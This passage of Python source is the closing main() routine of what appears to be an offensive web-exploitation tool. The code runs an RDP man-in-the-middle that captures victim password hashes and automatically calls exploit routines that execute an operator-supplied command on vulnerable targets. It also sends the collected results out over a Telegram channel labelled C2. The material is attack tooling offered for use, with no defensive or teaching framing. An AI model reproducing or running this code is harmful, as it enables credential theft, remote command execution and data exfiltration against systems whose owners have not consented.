            if start.get("started"):
                log.info("RDP MITM running — point victim RDP client at :%d",
                         args.rdp_mitm_port)
                log.info("Captured hashes will land in: %s", args.rdp_mitm_out)
                try:
                    mitm.run_blocking()
                except KeyboardInterrupt:
                    log.info("RDP MITM stopped by user")
                    mitm.stop()

        # --- proof mode: prove each hit by actually exploiting it ---
        if args.prove and result.get("vulnerabilities"):
            if hud:
                hud.set_phase("prove", "attempting exploitation for each hit")
            for v in result["vulnerabilities"]:
                name = v.get("vulnerability", "")
                # Match by class name (which produces the vuln name in the result)
                for cls in EXPLOIT_REGISTRY:
                    if not hasattr(cls, "exploit"):
                        continue
                    try:
                        inst = cls(args.url)
                        # Try all classes that have exploit() — the ones
                        # whose vuln name matches will return real output
                        out = inst.exploit(args.url, args.prove_command)
                        if out:
                            v["proof"] = out[:512]
                            v["severity"] = "confirmed"
                            break
                    except Exception as e:
                        log.debug("exploit() on %s: %s", cls.__name__, e)
                        continue

        if args.telegram:
            if TelegramRateLimiter and CONFIG:
                tg = TelegramC2()
                tg_lim = TelegramRateLimiter(CONFIG.telegram,
                                             state_file=".webcve_telegram_state.json")
                tg_lim.send_message(tg, json.dumps(result, indent=2)[:4000])
            else:
                TelegramC2().send_message(json.dumps(result, indent=2)[:4000])

    except KeyboardInterrupt:
        log.warning("interrupted by user (Ctrl+C)")
        if hud:
            hud.set_phase("interrupted", "Ctrl+C received")
    finally:
        if hud:
            hud.stop()
            if result is not None:
                hud.print_summary(result)

    if result is not None:
        print(json.dumps(result, indent=2))
    else:
        print(json.dumps({"interrupted": True, "url": args.url}, indent=2))


if __name__ == '__main__':
    main()
